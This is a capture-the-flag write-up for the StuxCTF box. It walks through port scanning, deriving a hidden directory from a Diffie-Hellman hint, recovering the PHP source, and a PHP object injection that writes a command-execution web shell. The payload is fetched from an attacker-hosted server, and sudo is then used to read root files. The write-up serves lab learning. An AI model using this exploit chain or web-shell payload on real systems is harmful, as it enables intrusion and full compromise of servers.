# StuxCTF — Writeup
Author: Alikay_h
## Enumeration

I started with a full Nmap scan to identify the available services:

```bash
nmap -sC -sV -p- --min-rate 2000 -oN stux_full.nmap <TARGET_IP>
```

Only two ports were open:

- **22/tcp** — SSH
- **80/tcp** — HTTP (Apache 2.4.18 on Ubuntu 16.04)

The scan also revealed an interesting entry in `robots.txt`:

```text
/StuxCTF/
```

However, accessing `/StuxCTF/` returned a 404 response. It was simply a hint pointing towards a hidden directory.

## Finding the Hidden Directory

I checked the source code of the main page and found the following comment:

```html
<!-- The secret directory is...
p: <LARGE_PRIME>;
g: 7;
a: 330;
b: 450;
g^c: <LARGE_VALUE>;
-->
```

These parameters pointed to a three-party Diffie-Hellman key exchange.

The goal was to calculate the shared secret:

\[
g^{abc} \bmod p
\]

Since the page exposed \(g^c\), along with the values of \(a\) and \(b\), I could calculate the secret directly using Python:

```python
p = <LARGE_PRIME>
gc = <LARGE_VALUE>

print(str(pow(gc, 330 * 450, p))[:128])
```

The resulting 128-digit number was the name of the hidden directory.

I accessed it and saved the response:

```bash
curl -sS -D - "http://<TARGET_IP>/<HIDDEN_DIR>/" -o stux_secret.html
```

This time, the server returned HTTP 200 with the message:

> Follow the white rabbit..

Another source-code comment revealed the next hint:

```html
<!-- hint: /?file= -->
```

## Source Code Disclosure

The `file` parameter looked interesting, so I tried requesting `index.php`:

```bash
curl -sS -D - "http://<TARGET_IP>/<HIDDEN_DIR>/?file=index.php" -o stux_a.html
```

Instead of the PHP source, the application returned a large hexadecimal string.

My first attempt was to use PHP's filter wrapper:

```bash
curl -sS "http://<TARGET_IP>/<HIDDEN_DIR>/?file=php://filter/convert.base64-encode/resource=index.php"
```

But the application responded with:

```text
File no Exist!
```

Looking at the response more closely, I realized the source disclosure used a custom encoding process:

1. Base64 encoding
2. String reversal
3. Hexadecimal encoding

After reversing these operations, I recovered the PHP source:

```php
error_reporting(0);

class file {
    public $file = "dump.txt";
    public $data = "dump test";

    function __destruct(){
        file_put_contents($this->file, $this->data);
    }
}

$file_name = $_GET['file'];

if(isset($file_name) && !file_exists($file_name)){
    echo "File no Exist!";
}

if($file_name=="index.php"){
    $content = file_get_contents($file_name);
    $tags = array("", "");

    echo bin2hex(
        strrev(
            base64_encode(
                nl2br(str_replace($tags, "", $content))
            )
        )
    );
}

unserialize(file_get_contents($file_name));
```

Three details immediately caught my attention:

- `error_reporting(0)` suppresses PHP warnings and errors.
- The `file_exists()` condition only prints a message. There is no `exit` or `die`, so execution continues.
- The application passes the contents of the supplied file directly to `unserialize()`.

The `file` class also had a particularly interesting destructor:

```php
function __destruct(){
    file_put_contents($this->file, $this->data);
}
```

This meant that a serialized object could control both the destination filename and the content written to it.

The application was vulnerable to PHP Object Injection, with the destructor providing a file-writing primitive.

## Exploiting PHP Object Injection

I created a serialized object that would write a PHP command-execution script:

```bash
printf 'O:4:"file":2:{s:4:"file";s:9:"shell.php";s:4:"data";s:30:"<?php system($_GET['"'"'cmd'"'"']); ?>";}' > /tmp/stux/payload.txt
```

The important detail here was the serialized string length. PHP expects the declared string length to match the actual byte length exactly. My initial estimate was incorrect, and `error_reporting(0)` made troubleshooting less straightforward.

Next, I hosted the payload using Python's built-in HTTP server:

```bash
cd /tmp/stux
python3 -m http.server 8000 --bind 0.0.0.0
```

I then supplied the remote payload URL to the vulnerable parameter:

```bash
curl -sS -D - "http://<TARGET_IP>/<HIDDEN_DIR>/?file=http://<ATTACKER_IP>:8000/payload.txt" -o /dev/null
```

The application fetched the remote content, deserialized the object, and triggered its destructor.

I initially checked the web root:

```bash
curl -sS "http://<TARGET_IP>/shell.php?cmd=id"
```

It returned a 404.

The shell had actually been written inside the application's directory. After correcting the URL:

```bash
curl -sS "http://<TARGET_IP>/<HIDDEN_DIR>/shell.php?cmd=id"
```

I received:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The command execution was working as expected.

## Privilege Escalation

Before spending time on further enumeration, I checked the available sudo permissions:

```bash
curl -sS "http://<TARGET_IP>/<HIDDEN_DIR>/shell.php?cmd=sudo+-l+2>%261"
```

The output was:

```text
User www-data may run the following commands on ubuntu:
    (ALL) NOPASSWD: ALL
```

That was all I needed. The `www-data` account could execute commands as any user, including root, without a password.

I checked `/etc/passwd` and identified `grecia` as the target user.

To locate the user flag:

```bash
curl -sS "http://<TARGET_IP>/<HIDDEN_DIR>/shell.php?cmd=find+/home+-name+user.txt+2>/dev/null"
```

Then I retrieved it:

```bash
curl -sS "http://<TARGET_IP>/<HIDDEN_DIR>/shell.php?cmd=sudo+cat+/home/grecia/user.txt"
```

Finally, the root flag:

```bash
curl -sS "http://<TARGET_IP>/<HIDDEN_DIR>/shell.php?cmd=sudo+cat+/root/root.txt"
```

Both flags were successfully retrieved. Their values have been redacted.

## What I Learned

A few things stood out during this box.

First, entries in `robots.txt` are not necessarily valid paths. Sometimes they are simply clues that need to be investigated further.

Second, when reviewing PHP conditions, it is important to distinguish between printing an error message and actually stopping execution. In this case, `file_exists()` returned false for the remote URL, but the application continued to `file_get_contents()` and `unserialize()`.

The combination of user-controlled input, remote file fetching, and PHP deserialization made the object injection possible.

Another detail worth remembering is that `file_put_contents()` was using a relative path. The file was created in the application's working directory rather than the web root, which explained why my first shell request returned a 404.

Finally, I should have checked `sudo -l` immediately after obtaining command execution. On this machine, privilege escalation was already available, so additional enumeration would have been unnecessary.

**The main takeaway:** never overlook seemingly harmless PHP behavior, especially when user-controlled input reaches `unserialize()` and a class destructor performs filesystem operations.
